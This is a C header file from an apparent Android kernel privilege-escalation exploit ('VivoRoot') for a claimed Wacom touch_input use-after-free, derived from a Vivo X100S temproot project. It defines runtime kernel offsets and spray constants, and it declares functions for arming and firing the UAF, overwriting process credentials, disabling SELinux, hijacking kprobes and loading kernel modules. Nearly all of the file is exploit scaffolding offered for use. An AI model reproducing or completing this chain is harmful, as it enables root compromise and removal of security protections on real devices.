/*
 * CVE-2026-99491 wacom sibling touch_input UAF - runtime profile header.
 *
 * Derived from YOUIMARK/cve-2026-99491-vivo-x100s-temproot (MIT).
 * Modified for VivoRoot: all per-build kernel offsets/addresses are loaded at
 * runtime from a key=value profile file generated from the device's boot.img,
 * instead of being baked into target.h at compile time.
 */
#ifndef WACOM99491_H
#define WACOM99491_H

#define _GNU_SOURCE
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/input.h>
#include <linux/uhid.h>
#include <poll.h>
#include <sched.h>
#include <signal.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/utsname.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#define TRACE "/sys/kernel/tracing"

struct wprof {
    char release[128];
    char tag[96];

    unsigned long long sym_inject_event;
    unsigned long long sym_selinux_state;
    unsigned long long sym_sysctl_bootid;
    unsigned long long sym_tp_sys_exit;
    unsigned long long sym_kptr_restrict;
    unsigned long long sym_module_notify_list;
    unsigned long long sym_load_module;
    unsigned long long sym_kprobe_table;
    unsigned long long sym_aggr_pre_handler;
    unsigned long long sym_pre_handler_kretprobe;
    unsigned long long sym_modules;

    unsigned long long timer_site_static;
    unsigned long long timer_site_low21;
    unsigned long long cred_site_low21;
    unsigned long long task_site_low21;

    unsigned int timer_burst;
    unsigned int timer_alloc;
    unsigned int task_alloc_bytes;
    unsigned int task_alloc_max;
    unsigned int uhid_dev_req;
    unsigned int uhid_dev_alloc;
    unsigned int dev_alloc_req;
    unsigned int dev_alloc_size;
    unsigned int cred_size;

    unsigned int idev_evbit, idev_swbit, idev_sw, idev_event, idev_grab;
    unsigned int idev_event_lock, idev_num_vals, idev_max_vals, idev_vals;
    unsigned int idev_hlist, idev_inhibited;
    unsigned int ih_open, ih_dev, ih_handler, ihandler_event, ihandler_events;
    unsigned int uhid_input_data;

    unsigned int cred_uid, cred_euid, cred_fsuid, cred_securebits;
    unsigned int cred_cap_effective, cred_cap_bset;
    unsigned int ts_real_cred, ts_cred, ts_comm;
    unsigned int tp_funcs, ti_flags, ti_cpu;

    unsigned long long target_bounds_lo, target_bounds_hi;
    unsigned int selinux_window_back;

    /* gate.c / module & kprobe geometry (from BTF + target Image) */
    unsigned int mnb_head_off;
    unsigned int tp_name_off;
    unsigned int kp_hlist_off, kp_list_off, kp_addr_off, kp_pre_off;
    unsigned long long gate_strtab_hint;
    unsigned int gate_idx_rel_off, gate_entry_len;
};

extern struct wprof g_p;
int prof_load(const char *path);

/* Runtime profile fields mapped onto the original macro names. */
#define TARGET_BUILD_TAG g_p.tag
#define TIMER_BURST g_p.timer_burst
#define SYM_INJECT_EVENT g_p.sym_inject_event
#define SYM_SELINUX_STATE g_p.sym_selinux_state
#define SYM_SYSCTL_BOOTID g_p.sym_sysctl_bootid
#define SYM_TP_SYS_EXIT g_p.sym_tp_sys_exit
#define IDEV_EVBIT g_p.idev_evbit
#define IDEV_SWBIT g_p.idev_swbit
#define IDEV_SW g_p.idev_sw
#define IDEV_EVENT g_p.idev_event
#define IDEV_GRAB g_p.idev_grab
#define IDEV_EVENT_LOCK g_p.idev_event_lock
#define IDEV_NUM_VALS g_p.idev_num_vals
#define IDEV_MAX_VALS g_p.idev_max_vals
#define IDEV_VALS g_p.idev_vals
#define IDEV_HLIST g_p.idev_hlist
#define IDEV_INHIBITED g_p.idev_inhibited
#define IH_OPEN g_p.ih_open
#define IH_DEV g_p.ih_dev
#define IH_HANDLER g_p.ih_handler
#define IHANDLER_EVENT g_p.ihandler_event
#define IHANDLER_EVENTS g_p.ihandler_events
#define UHID_INPUT_DATA g_p.uhid_input_data
#define UHID_DEV_REQ ((unsigned long long)g_p.uhid_dev_req)
#define UHID_DEV_ALLOC ((unsigned long long)g_p.uhid_dev_alloc)
#define CRED_UID g_p.cred_uid
#define CRED_CAP_EFFECTIVE g_p.cred_cap_effective
#define CRED_CAP_BSET g_p.cred_cap_bset
#define CRED_SECUREBITS g_p.cred_securebits
#define TP_FUNCS g_p.tp_funcs
#define TI_FLAGS g_p.ti_flags
#define TI_CPU g_p.ti_cpu
#define TIMER_SITE_STATIC g_p.timer_site_static
#define TIMER_SITE_LOW21 g_p.timer_site_low21
#define TIMER_ALLOC ((unsigned long long)g_p.timer_alloc)
#define TASK_SITE_LOW21 g_p.task_site_low21
#define TASK_ALLOC_BYTES ((unsigned long long)g_p.task_alloc_bytes)
#define TASK_ALLOC_MAX ((unsigned long long)g_p.task_alloc_max)
#define TARGET_BOUNDS_LO g_p.target_bounds_lo
#define TARGET_BOUNDS_HI g_p.target_bounds_hi
#define DEV_ALLOC_REQ ((unsigned long long)g_p.dev_alloc_req)
#define DEV_ALLOC_SIZE ((unsigned long long)g_p.dev_alloc_size)
#define SPRAY_LEN 1664UL
#define SPRAY_DEFAULT 4096
#define SPRAY_PAIRS 24
#define SELINUX_WINDOW_BACK g_p.selinux_window_back
#define SELINUX_WINDOW_SYN_ZERO 1
#define SELINUX_WINDOW_VIA_CHAIN 0
#define SELINUX_WINDOW_CODE 0x0001U

#define WACOM_VID 0x056a
#define PAIR_PHYS "uhidpair/99"
#define NAME_TOUCH "wacom-pair-touch"
#define NAME_PAD "wacom-pair-pad"
#define CHILD_HELLO 0x52445931
#define CHILD_MAGIC 0x50474552

#define CHAIN_H_OFF 0x200U
#define CHAIN_P_OFF 0x280U
#define CHAIN_D_OFF 0x320U
#define CHAIN_E_OFF 0x980U

struct child_report {
    int magic;
    int uid, euid;
};

#define PAIR_BIND_MS 3000
#define STORE_ATTEMPTS 3
#define MAX_DEV_CANDS 16

int now_ms(void);
void wlog(const char *fmt, ...);
int wr_file(const char *path, const char *data);
int rd_file(const char *path, char *out, size_t cap);
long rd_num(const char *path);
unsigned u32le(const unsigned char *b, size_t o);
unsigned long long u64le(const unsigned char *b, size_t o);

static inline void pin_cpu(int cpu)
{
    cpu_set_t s;

    CPU_ZERO(&s);
    CPU_SET(cpu, &s);
    (void)sched_setaffinity(0, sizeof(s), &s);
}

static inline int is_kernel_ptr(unsigned long long v)
{
    return (v >> 48) == 0xffffULL;
}

static inline int is_writable(unsigned long long runtime, unsigned long long slide)
{
    unsigned long long link = runtime - slide;

    return link >= TARGET_BOUNDS_LO && link < TARGET_BOUNDS_HI;
}

extern const char *g_completion_path;
extern int g_run_finished;
void finish_run(void);

/* trace.c */
void ring_grow(int kb);
void ring_restore(void);
int trace_enable(void);
void trace_disable_events(void);
void trace_start(void);
void trace_stop(void);
long trace_read_all(unsigned char *buf, size_t cap);
unsigned long long calibrate_slide(int cpu, unsigned char *raw, size_t cap);
int oracle_find_cands(const unsigned char *b, size_t n, unsigned long long *out, int max);
int oracle_find_freed(const unsigned char *b, size_t n, int pid,
                      const unsigned long long *cands, int ncand,
                      unsigned long long *out);
int oracle_spray_hit(const unsigned char *b, size_t n, int pid,
                     unsigned long long dev);
int scan_uhid_dev(const unsigned char *b, size_t n, int pid, unsigned long long *out);

/* uaf.c */
int spray_setup(void);
void spray_release(void);
int wacom_touch_create(int *touch_fd, char *touch_node, size_t node_sz);
int wacom_pad_create(int *pad_fd);
int find_touch_node(const char before[][16], int nbefore, char *out, size_t outsz, long timeout_ms);
int touch_hold(const char *node);
int wacom_pad_mute(int pad_fd);
int uhid_destroy(int fd);
unsigned long long uaf_arm(unsigned long long target, int syn_zero, int spray_count);
int uaf_fire(void);
void uaf_disarm(void);
int write_store(unsigned long long target, int syn_zero, int spray_count);
int write_store_retry(unsigned long long target, int syn_zero, int spray, const char *what);
int chain_store_word(unsigned long long target, unsigned int code,
                     unsigned int value, unsigned long long slide, int spray);
int chain_set_bset(unsigned long long cred, unsigned long long slide, int spray);

/* cred.c */
int discover_cred(int cpu, unsigned char *raw, size_t cap,
                  pid_t *out_pid, int *out_go, int *out_st,
                  unsigned long long *out_cred, unsigned long long *out_task);
int patch_cred(unsigned long long cred, int spray);

/* vr.c / selinux.c */
int vr_disarm(unsigned long long task, unsigned long long slide, int spray);
void safemode_disable(void);
int selinux_window_target(unsigned long long slide, unsigned long long *out);
int selinux_window_store(unsigned long long slide, int spray);

/* gate.c */
int gate_open_all(unsigned long long slide, int spray, const char *work_dir);
int gate_debug_kprobes(unsigned long long slide, int spray);
void gate_cleanup_kprobe(void);
long long finit_module_file(const char *path, const char *params);
int load_ko_preferred(const char *path, const char *params, int allow_finit);

/* stage.c */
int stage_run_script(const char *script_path);
void stage_park_forever(void);

#endif /* WACOM99491_H */
